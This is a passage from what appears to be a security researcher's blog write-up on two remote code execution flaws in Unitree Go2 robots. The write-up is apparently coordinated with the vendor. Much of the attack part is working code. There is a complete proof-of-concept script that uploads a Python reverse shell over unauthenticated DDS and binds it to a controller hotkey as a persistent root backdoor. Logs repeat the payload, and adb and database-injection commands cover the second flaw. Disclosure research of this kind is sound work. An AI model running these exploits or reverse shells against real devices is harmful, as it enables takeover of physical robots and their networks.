After accepting the malicious code, the robot needs to store it somewhere. The `hotkey_manager.py` module handles this, writing the code to a `.py` file in `/unitree/etc/programming/`.

`hotkey_manager.py` handles a lot, such as deleting the old program file.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.58.43@2x.png)

hotkey_manager.py

And creating our new program file. I'll mention it in passing, but there is a path traversal in the path construction if the `program_uuid` is something like `../../../../tmp/something`. There's more going on here, but it's not important for our exploit.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-14.10.36@2x.png)

hotkey_manager.py

To further understand the code above, we must know where `PROGRAMMING_DIR` and `program_cache` comes from. Remember `actuator_manager.py` stores our code in memory via `hotkey_manager.add_program_cache(chunk_content)` and `hotkey_manager.py` defines `PROGRAMMING_DIR` as `/unitree/etc/programming/`.

There are a lot more bugs here that are not related to CVE-2026-27509. After writing the file, the robot sends a success response.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-14.04.14@2x.png)

actuator_manager.py

### 5\. Persistent Hotkey Binding

The robot binds the uploaded python saved to disk to a controller keybinding. This binding is stored in a text file, creating a persistent *backdoor*.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-14.18.24@2x.png)

hotkey_manager.py

This survives the reboot because the file is read when `actuator_manager.py` starts up as defined in `self.load_hotkey_list()` of `hotkey_manager.py` 's `_init_`. The in-memory mapping is fetched from `hotkey_list.txt`. From this point on, whenever the robot powers on, something like this persists (assuming our file is called `revshell.py`)

```ruby
root@Unitree:/unitree/etc/programming# cat hotkey_list.txt
L1+Y None
L2+Y None
R1+Y revshell
```

When the Go2 powers on, `actuator_manager.py` starts and loads `hotkey_list.txt`. It sees that `R1+Y` is bound to `revshell` which acts like a pointer to our DDS uploaded Python script stored at `/unitree/etc/programming/`. When `R1+Y` is pressed, `revshell.py` is triggered to run.

### 6\. Uncontrolled Root Execution

Execution of `revshell.py` happens in two parts: detecting the button press, and spawning the program.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-14.26.34@2x.png)

actuator_manager.py

No restrictions, no timeouts, no resource limits. The only check is preventing two scripts from running simultaneously. Beyond that, `script_path` is passed directly to `python3` and executed as root... no sanitization, no questions asked. 👍

* * *

## Remote Code Execution in Version 1.1.7 (CVE-2026-27509)

A POC was written to exploit those issues & affects versions V1.1.7 through sometime before V1.1.11. However, the V1.1.11 EDU variant of the Unitree Go2 remains vulnerable.

Here's what the attack chain looks like from the victim's perspective once the PoC is run.

```lua
1. Attacker runs POC targetting victim Go2 
                       ↓
2. Victim presses R1+Y on physical controller
                       ↓
3. Controller sends DDS message on "rt/wirelesscontroller" topic
                       ↓
4. physical_remote_control_key_monitoring() receives message
                       ↓
5. Calls process_btn_type(hotkey_manager, BtnType.R1ANDY)
                       ↓
6. Looks up program UUID for "R1+Y" → finds "revshell"
                       ↓
7. Constructs path → /unitree/etc/programming/revshell.py
                       ↓
8. Spawns thread → run_script('/unitree/etc/programming/revshell.py')
                       ↓
9. subprocess.Popen(['python3', 'revshell.py'])
                       ↓
10. Code gets executed, attacker listener catches the reverse shell
```

To run the PoC, you'll need [CycloneDDS](https://github.com/eclipse-cyclonedds/cyclonedds?ref=boschko.ca) which was a pain in my asshole to get working. I recommend using a Debian-based machine. The PoC includes some abstraction provided by the [unitree_sdk2_python](https://github.com/unitreerobotics/unitree_sdk2_python?ref=boschko.ca) project. **Immense props & respect to those guys** 👏.

Our DDS messages must conform to a specific data structure defined by Unitree in IDL files. That SDK converts them to Python classes for us. I should mention that you don't *need* to use the repo... You can use the standalone IDL files with a bit of finagling. I simply don't want to explain everything. To run the POC setup the following environment:

```bash
sudo apt install -y python3.12 python3.12-venv && \
python3.12 -m venv py312_venv && \
source py312_venv/bin/activate 

sudo apt update
sudo apt install -y git cmake build-essential pkg-config libssl-dev liblttng-ust-dev

git clone https://github.com/eclipse-cyclonedds/cyclonedds.git
cd cyclonedds && mkdir build && cd build
cmake .. -DCMAKE_INSTALL_PREFIX=/usr/local
make -j$(nproc)
sudo make install

git clone https://github.com/unitreerobotics/unitree_sdk2_python.git
cd unitree_sdk2_python
pip3 install -e .
```

Before we run the POC we'll first validate that no controller bindings have been created and no additional files exist in `/unitree/etc/programming` besides `info.txt` and `hotkey_list.txt`.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/hotkey_list.txt.png)

This is the log spew of actuator_manager.py

The actuator service will run as root by default on boot. To gain better visuals of what is going on under the hood, we've killed it and ran it `actuator_manager.py` ourselves.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.21.47@2x.png)

This is the log spew of actuator_manager.py

To make documenting the exploit *cleaner*, we connected the robot directly to the router via Ethernet and added routes on our attacker machine to reach the Go2's network through its external IP.

```
sudo route add -net 192.168.123.0/24 192.168.1.7
(192.168.1.2) at 96:94:f7:af:82:d2 on en0 Attacker IP
(192.168.1.7) at 7e:1d:75:60:f5:89 on en0 Robot IP (wlan0)
```

With these routes set CycloneDDS's explicit peer configuration takes care of the rest.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-30-at-08.15.03@2x.png)

This is the log spew of actuator_manager.py

The Go2's on-device access point is another valid entry point. Our PoC sidesteps it by connecting the robot directly to our network, keeping the RCE unauthenticated. In the wild, the access point is the more realistic vector where the Go2 network is auth-gated only by a broadcasted password protected SSID. There's also a more involved setup via a direct Ethernet connection from the attacker's PC to the robot, but that's a lot to get into 💀.

Below is the POC that achieves RCE on Unitree Go2 via DDS on V1.1.7 and V1.1.11 EDU.

```python
#!/usr/bin/env python3
import sys
import json
import os
import time
from cyclonedds.domain import DomainParticipant
from cyclonedds.topic import Topic
from cyclonedds.pub import DataWriter
from cyclonedds.sub import DataReader
from cyclonedds.core import Qos, Policy
from cyclonedds.util import duration
from unitree_sdk2py.idl.unitree_api.msg.dds_ import (
    Request_, RequestHeader_, RequestIdentity_, RequestLease_, RequestPolicy_, Response_
)

# inline DDS config 
os.environ['CYCLONEDDS_URI'] = '''<CycloneDDS>
  <Domain id="0">
    <General>
      <NetworkInterfaceAddress>auto</NetworkInterfaceAddress>
    </General>
    <Discovery>
      <Peers>
        <Peer address="192.168.123.161"/>
      </Peers>
    </Discovery>
  </Domain>
</CycloneDDS>'''

# change this to ur machine
LHOST = "192.168.1.2"
LPORT = 4444

# rs payload
revshell_code = f"""
import socket
import subprocess
import os

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('{LHOST}', {LPORT}))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(['/bin/bash', '-i'])
"""

dp = DomainParticipant(0)

# pain in my asshole
qos = Qos(
    Policy.Reliability.BestEffort,
    Policy.Durability.Volatile,
    Policy.History.KeepLast(depth=1)
)

writer = DataWriter(dp, Topic(dp, 'rt/api/programming_actuator/request', Request_, qos=qos))
reader = DataReader(dp, Topic(dp, 'rt/api/programming_actuator/response', Response_))

time.sleep(5)

req_id = int(time.time() * 1000)

payload = {
    "program_content": {
        "chunk_index": 1,
        "total_chunk_num": 1,
        "chunk_content": revshell_code
    },
    "program_uuid": "revshell",
    "bind_hotkey": "R1+Y" 
}

req = Request_(
    header=RequestHeader_(
        identity=RequestIdentity_(id=req_id, api_id=1002),
        lease=RequestLease_(id=0),
        policy=RequestPolicy_(priority=0, noreply=False)
    ),
    parameter=json.dumps(payload),
    binary=b""
)

writer.write(req)
print(f"sent revshell payload (id={req_id})")
print(f"connects back to {LHOST}:{LPORT}")

timeout = time.time() + 5
got_response = False

while time.time() < timeout:
    samples = reader.take(10)
    for sample in samples:
        if hasattr(sample, 'header') and sample.header.identity.id == req_id:
            code = sample.header.status.code
            if code == 0:
                print("upload ok")
                print("start listener & press R1+Y on controller")
            else:
                print(f"failed: {code}")
            got_response = True
            break
    if got_response:
        break
    time.sleep(0.1)

if not got_response:
    print("no response conf file write and .txt change")
```

Successful exploitation will result in the following output.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/sent-revshell-payload--id-1761748169627-.png)

This is the log spew of actuator_manager.py

After the exploit runs, the `/unitree/etc/programming` directory contains a new file `revshell.py`, and the contents of `hotkey_list.txt` will show a mapped `R1+Y` binding pointing to the chunked `revshell` content.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.49.00@2x.png)

This is the log spew of actuator_manager.py

If we go back to our `actuator_manager.py` we'll see the following.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.32.36@2x.png)

This is the log spew of actuator_manager.py

The initial access isn't captured in the `actuator_manager.py` output. We'll look at Wireshark to fill in the blanks.

During DDS Discovery, the robot broadcasts all its available services to the network. Frame `2181` lists the robot's published topics (data streams it sends out). This reveals a `rt/api/programming_actuator/response` topic, suggesting a programming service exists, but not showing how to access it. Frame `2182` lists the robot's subscribed topics (what it's listening for). It shows the robot accepts `Request_` messages on `rt/api/programming_actuator/request`. This is the equivalent of the robos blasting to the world with a " *you can send stuff to `rt/api/programming_actuator/request`, and I'll do stuff with i* t" messages.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-12.16.56@2x.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

We can see that we (192.168.1.2) subscribed to the `programming_actuator` topic by announcing ourselves as a writer. This message effectively tells the robot, " *I am a valid publisher for the `rt/api/programming_actuator/request` topic. Please accept data from me* ". The robot's DDS implementation accepts this subscription because there's no authentication.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-11.42.35@2x.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

Frame `5371` is where we send out data to the topic. The payload is a JSON object containing our Python reverse shell, which gets delivered via the DDS DATA message.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-20.03.03@2x.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

The capture shows numerous `dispose` and `unregister` messages. This is the standard DDS protocol for leaving the network. The robot unregisters all its endpoints, including the `programming_actuator` service. The `actuator_manager.py` logs confirm the attack chain.

We can see the UDP packet arrive, get deserialized from JSON into a `Request_` object, and is passed to `process_sample(hotkey_manager, sample)` for processing. The payload in the network capture matches the application logs.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-11.53.26@2x.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

```swift
2025-10-29 22:32:13,057 - actuator_manager - DEBUG - [actuator_manager] process_sample() sample=Request_(
  header=RequestHeader_(
    identity=RequestIdentity_(id=1761748332960, api_id=1002), 
    lease=RequestLease_(id=0), 
    policy=RequestPolicy_(priority=0, noreply=False)
  ), 
  parameter='{"program_content": {"chunk_index": 1, "total_chunk_num": 1, 
    "chunk_content": "\\nimport socket\\nimport subprocess\\nimport os\\n\\n
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\\n
    s.connect((\\'192.168.1.2\\', 4444))\\n
    os.dup2(s.fileno(), 0)\\n
    os.dup2(s.fileno(), 1)\\n
    os.dup2(s.fileno(), 2)\\n
    subprocess.call([\\'/bin/bash\\', \\'-i\\'])\\n"}, 
  "program_uuid": "revshell", 
  "bind_hotkey": "R1+Y"}', 
  binary=[]
)
```

Now that the robot has logged our payload. We can see it extracted `api_id=1002` from the message header. Remember, this `1002` ID informs the robot that this is a "code upload request".

```
2025-10-29 22:32:13,058 - actuator_manager - DEBUG - [actuator_manager] process_sample() api_id=1002
2025-10-29 22:32:13,058 - actuator_manager - DEBUG - [actuator_manager] process_sample() identity_id=1761748332960
```

It then logs the correlation ID for tracking the response. You can see the robot logs the JSON string (from the `parameter` field) again. At this point, the robot has logged your attack twice in different formats 😅.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-11.53.44@2x.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

The robot then calls `update_hotkey_list(bind_hotkey='R1+Y', uuid='revshell')`.

```
2025-10-29 22:32:13,060 - actuator_manager - DEBUG - [actuator_manager] [hotkeyManager] update_hotkey_list() bind_hotkey=R1+Y
2025-10-29 22:32:13,061 - actuator_manager - DEBUG - [actuator_manager] [hotkeyManager] update_hotkey_list() uuid=revshell
```

Which sets the hotkey `R1+Y` and program UUID `revshell`.

```javascript
2025-10-29 22:32:13,061 - actuator_manager - DEBUG - [actuator_manager] [hotkeyManager] update_hotkey_list() OLD hotkey_list=
[{'hotkey': 'L1+Y', 'program_uuid': ''}, 
 {'hotkey': 'L2+Y', 'program_uuid': ''}, 
 {'hotkey': 'R1+Y', 'program_uuid': ''}]
```

Before the hotkey binding state change, we can see there were no previous bindings. Then we see it writing our Python payload to disk.

```swift
2025-10-29 22:32:13,062 - actuator_manager - DEBUG - [actuator_manager] [hotkeyManager] create_new_program_file() file_name=/unitree/etc/programming/revshell.py
content has been written to /unitree/etc/programming/revshell.py.

2025-10-29 22:32:13,063 - actuator_manager - DEBUG - [actuator_manager] [hotkeyManager] update_associated_file() file_name=/unitree/etc/programming/hotkey_list.txt

2025-10-29 22:32:13,063 - actuator_manager - DEBUG - [actuator_manager] [hotkeyManager] update_associated_file() file /unitree/etc/programming/hotkey_list.txt content has been updated
```

It updates the `hotkey_list.txt`.

```javascript
2025-10-29 22:32:13,064 - actuator_manager - DEBUG - [actuator_manager] [hotkeyManager] update_hotkey_list() NEW hotkey_list=
[{'hotkey': 'L1+Y', 'program_uuid': ''}, 
 {'hotkey': 'L2+Y', 'program_uuid': ''}, 
 {'hotkey': 'R1+Y', 'program_uuid': 'revshell'}]
```

It then logs the after state, showing that the backdoor is now bound. This acts as a "success response" I'm guessing.

```
2025-10-29 22:32:13,064 - actuator_manager - DEBUG - [actuator_manager] send_response() api_id=1002
2025-10-29 22:32:13,065 - actuator_manager - DEBUG - [actuator_manager] send_response() identity_id=1761748332960
2025-10-29 22:32:13,065 - actuator_manager - DEBUG - [actuator_manager] send_response() code=0
```

Finally, the robot receives a DDS metadata sample (not actual data). `sample=InvalidSample(key=b'\x00...')`. This is DDS housekeeping.

```rust
2025-10-29 22:32:13,166 - actuator_manager - DEBUG - [actuator_manager] samples_number=1
2025-10-29 22:32:13,166 - actuator_manager - DEBUG - [actuator_manager] process_sample() ------------------------
2025-10-29 22:32:13,166 - actuator_manager - DEBUG - [actuator_manager] process_sample() sample=InvalidSample(key=b'\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00', sample_info=SampleInfo(...))
```

Now, if we power on our controller and press `R1+Y` simultaneously...

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-30-at-08.27.38@2x.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

We can see that the new thread is spawned, running the script `/unitree/etc/programming/reveshell.py`.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-19.21.28@2x.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

> Tada 🎉

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.30.18@2x.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

* * *

## New Challenges & Obstacles in Version 1.1.11

Unitree asked us to validate the DDS RCE on the V1.1.11 version. After reverting Go2 to the stock image and upgrading to that version, we noticed that the DDS topic broadcasts from the Go2 robot have changed significantly. We went from having `67` topics to only `4`, and `rt/api/programming_actuator/` was nowhere to be found.

```
[*] Joining DDS domain 0...
[*] Discovering topics from robot at 192.168.123.161...

1761841554.188194 [0]    6956286: config: //CycloneDDS/Domain/General: 'NetworkInterfaceAddress': deprecated element (CYCLONEDDS_URI+0 line 4)

[+] Found 4 active topics:
    → rt/api/obstacles_avoid/request
    → rt/api/sport/request
    → rt/api/vui/request
    → rt/wirelesscontroller_unprocessed
```

Initially we chalked it up to an update glitch, then assumed Unitree had finally implemented DDS-layer encryption. After some back and forth, we confirmed that wasn't the case... DDS encryption simply wasn't in the release.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-22.41.25@2x-1.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

We eventually noticed that V1.1.11's `cyclonedds.xml` had `EnableTopicDiscoveryEndpoints` set to `false`. When disabled, the built-in discovery endpoint is never created. Our understanding is that participants can still communicate on topics they already know about, but passive enumeration of the topic space via RTPS is no longer possible.

Topics on V1.1.11 simply aren't discoverable via RTPS without the certificate bearing the hardcoded keys. After many failed attempts to build out a full three-plugin harness with the CA cert, identity cert, and private key, topics remained undiscoverable.

```html
<Authentication>
  <Library initFunction="init_authentication" finalizeFunction="finalize_authentication" 
           path="./libdds_security_auth.so"/>
  <IdentityCA>file:./u9tnkSyytqlJ.crt</IdentityCA>
  <IdentityCertificate>file:./avsW9qEwxwLs.crt</IdentityCertificate>
  <PrivateKey>file:./NEWISjkkqOHK.crt</PrivateKey>
</Authentication>
```

On the Go2 Air, only `4` topics were visible and the V1.1.7 exploit didn't work. The EDU build of V1.1.11, however, remains vulnerable.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2026/01/image-2.png)

Telegram exchange with the Unitree Security Team confirming DDS RCE works on V1.1.11 EDU

## Environment Setup

We don't have access to the EDU firmware, so the DDS RCE exploit died with V1.1.11, but we still wanted to find a way to root it.

We grabbed an old Pixel phone Ruikai had lying around, rooted it with [Magisk](https://github.com/topjohnwu/Magisk/releases/tag/v29.0?ref=boschko.ca), and installed the [AlwaysTrustUserCerts](https://github.com/NVISOsecurity/AlwaysTrustUserCerts?ref=boschko.ca) module. From there we dropped a [Caido](https://caido.io/?ref=boschko.ca) certificate on the device to intercept traffic, spun up a Frida server, and threw `akabe1` certificate pinning bypass at it. The Unitree Go2 app launched cleanly & started routing straight through our proxy.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-30-at-23.44.51@2x.png)

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-09.29.01@2x.png)

We did this hoping to intercept traffic or inject JavaScript into Unitree's `vConsole`. To get to the console, connect to the Go2 via the app and tap the top-right corner until the green `vConsole` button appears in the bottom right.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.00.27@2x.png)

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.01.55@2x-1.png)

When clicked, we get access to the debugging console, where we can send JavaScript commands.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.01.21@2x.png)

Turns out the traffic is completely internal, originating from a subnet running inside the Go2 so none of it was hitting Caido. What we expected to see was a response structure on localhost looking something like:

```php
REQUEST_BODY
{"api_id": 1001, "data": "", "id": 80056, "topic": "rt/api/motion_switcher/request"}
window.ZHBridge.Core.callJsHandler({name: "appSendCmdToGo2",args: {
  topic: "rt/api/sport/request"
  api_id: 1030,
  data: "", id: 436472, priority: 0, length: 7
},argsCount: 7})

RESPONSE_BODY
{"type": "res", "topic": "rt/api/motion_switcher/response", "data": {"header": {"identity": {"api_id": 1001, "id": 80056}, "status": {"code": 0}}, "data": "{"form":"0","name":"mcf"}"}}
```

**This wasn't a dead end.** While the research from that rabbit hole deserves its own post, it's this setup that led us to the second RCE.

* * *

## A New Road to an Old Bug

After a few hours of nothing & a trip to Chipotle, we decided to look into *Function*.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.21.30@2x.png)

More specifically `Function > Programming` lets users pre-program the same tasking ability we were abusing over DDS. This was on our radar from the start & anything code-adjacent scratched that itch in the back of your brain.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.23.28@2x-1.png)

The image below makes the DDS RCE much easier to visualize. You can drag and drop motion, action, light, mode, and media tasks into a Scratch-like sequential programming interface. Its essentially a big AutoHotkey script, but for a robot dog.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/Screenshot_20251030-234611.png)

Sometimes it feels like the stars align. Turns out the only way to run these programs on the robot is to assign them to the same 3 keybinds the `actuator_manager.py` could use during our DDS RCE `L1+Y`, `L2+Y`, and `R1+Y` 😅 This is how the `hotkey_list.txt` is mapped by the end user via the Unitree app UI.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/Screenshot_20251030-233527.png)

At this point we had a good feeling we were back on the same vulnerable code path. What we needed to understand was how the saved files worked: how they were stored, how they were executed, and whether we could manipulate their contents.

We looked around a little longer and discovered that any user can upload their created scripts/programs to a shared marketplace & after some unknown process/time they get approuved and anyone can download & run them.

> One critical note before moving on: There's a social and marketplace angle to this vulnerability that carries real mass compromise opportunities.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.28.03@2x.png)

We poked around to see what other users were uploading & looking at the intercept capture we saw the following... Holy shit.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.28.55@2x.png)

After seeing this, I walked over to Ruikai, Frisbeed my laptop on his desk, and we both hit a simultaneous "LET'S FUCKING GOOOOOOOO" on instinct. As one does. For context, it was 11 PM, and I was flying home the next day. The clock is a cruel tyrant, but in that moment, time bent the knee.

The Go2 translates those visual programming blocks into Python and executes it directly through the same `programming_actuator` module 🕺 accepting a JSON payload with both the block representation and code, then running it straight through its internal `pyCode` interpreter.

At this point, we **100%** have an RCE... we just need to " *get"* RCE.

* * *

## Not All That Glitters is Gold

Unitree is running a Tencent Cloud EdgeOne WAF, so you can catch a `566` if you aren't careful.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.48.08@2x.png)

Our goal is to inject our raw Python code into the `pyCode` field of the JSON payload

Modifying the create request in-flight doesn't overwrite the code stored in the phone's local DB (expected & makes sense). The only way to inject our Python was to first create a simple program (`nodbhere`), intercept the subsequent rename POST request, and modify both the name (to `ok`) and the `pyCode` body at that point. The record was already created in the database by then, so the modification should stick.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-12.03.32@2x.png)

Looking at the content, the segment still hasn't changed to that of our malicious Python code.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.54.37@2x.png)

We looked at the community programming hub.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-16.24.03@2x.png)

We can tamper with the Publish POST request, and this time all modifications to the program body work. The only problem is the published program lands in a private "myself" endpoint (`mine` in the UI) and requires approval before going public. We can't run it by mapping it to a keybinding.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.57.03@2x.png)

While under review, the program can't be downloaded by anyone, including ourselves. It is, however, indexable. In our case, `nodbhere` was assigned ID `403`.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.59.56@2x.png)

Trying to download it returns a successful response, but nothing " *actually"* gets downloaded to our Programming scripts library*.*

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-12.01.22@2x.png)

Our malicious payload uploads cleanly and looks downloadable but when under review, the download is a black hole 🙂.

* * *

## Remote Code Execution in Version 1.1.11 (CVE-2026-27510)

We don't have time to let Unitree stumble on our vulnerability during whatever their approval process is. So we'll modify the database ourselves. With a rooted phone, editing the table record and reloading it with our malicious `pyCode` payload isn't a complicated process.

To obtain the database, run the following `adb` commands.

```swift
adb shell su -c 'cp /data/data/com.unitree.doggo2/databases/unitree_go2.db /sdcard/unitree_go2.db'

adb shell su -c 'cp /data/data/com.unitree.doggo2/databases/unitree_go2.db-wal /sdcard/unitree_go2.db-wal 2>/dev/null'

adb pull /sdcard/unitree_go2.db ./

adb pull /sdcard/unitree_go2.db-wal ./ 2>/dev/null

adb shell rm /sdcard/unitree_go2.db*
```

The record we'll be injecting our malicious code into lives in the database tables. In our case it's named `olivier`. A quick look confirms it's there.

`sqlite3 unitree_go2.db "SELECT _id, programme_name FROM dog_programme;"`

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.24.48@2x.png)

To view the contents of any program named above, run the following.

`sqlite3 unitree_go2.db "SELECT json_extract(programme_text, '$.pyCode') FROM dog_programme WHERE programme_name='olivier';"`

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-30-at-23.43.46@2x.png)

The goal here is to change out the current `pyCode` values with our own.

```swift
9|olivier|{"data":"{\"blocks\":{\"languageVersion\":0,\"blocks\":[{\"type\":\"start_program\",\"id\":\"*5DXb;WCH;#=G*@NK|1L\",\"x\":100,\"y\":100,\"deletable\":false,\"inputs\":{\"ACTION\":{\"block\":{\"type\":\"stretch_command\",\"id\":\"
n-;yWgf/ALkS.bj6CuAJ\"}}}}]}",\"pyCode\":\"===OUR MALICIOUS CODE HERE==="}
```

To easily achieve this, save the following code as `modify_db_v1.1.11_rce.py`.

```python
#!/usr/bin/env python3
"""
Utility for updating a Unitree GO custom programme's Python payload inside unitree_go2.db.

Example:
  python modify_db_v1.1.11_rce.py --db unitree_go2.db --programme olivier --pycode new_payload.py
"""

import argparse
import json
import sqlite3
import time
from pathlib import Path

def load_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Update the pyCode of a Unitree GO custom programme.")
    parser.add_argument(
        "--db",
        required=True,
        type=Path,
        help="Path to unitree_go2.db (works with a WAL file alongside it).",
    )
    parser.add_argument(
        "--programme",
        required=True,
        help="Value of dog_programme.programme_name to update (e.g. dick).",
    )
    parser.add_argument(
        "--pycode",
        required=True,
        type=Path,
        help="Path to the Python source to inject into programme_text['pyCode'].",
    )
    parser.add_argument(
        "--touch-time",
        action="store_true",
        help="Bump programme_time to the current epoch millis (matches app behaviour).",
    )
    return parser.parse_args()

def main() -> None:
    args = load_args()

    if not args.db.exists():
        raise SystemExit(f"Database not found: {args.db}")
    if not args.pycode.exists():
        raise SystemExit(f"pyCode file not found: {args.pycode}")

    new_pycode = args.pycode.read_text()

    with sqlite3.connect(args.db) as conn:
        conn.row_factory = sqlite3.Row
        row = conn.execute(
            "SELECT _id, programme_text, programme_time FROM dog_programme WHERE programme_name = ?",
            (args.programme,),
        ).fetchone()
        if row is None:
            raise SystemExit(f"No programme named {args.programme!r} in dog_programme.")

        try:
            payload = json.loads(row["programme_text"])
        except json.JSONDecodeError as exc:
            raise SystemExit(f"programme_text for {args.programme!r} is not valid JSON: {exc}") from exc

        if "pyCode" not in payload:
            raise SystemExit("programme_text does not contain a 'pyCode' field to update.")

        payload["pyCode"] = new_pycode
        new_programme_time = int(time.time() * 1000) if args.touch_time else row["programme_time"]

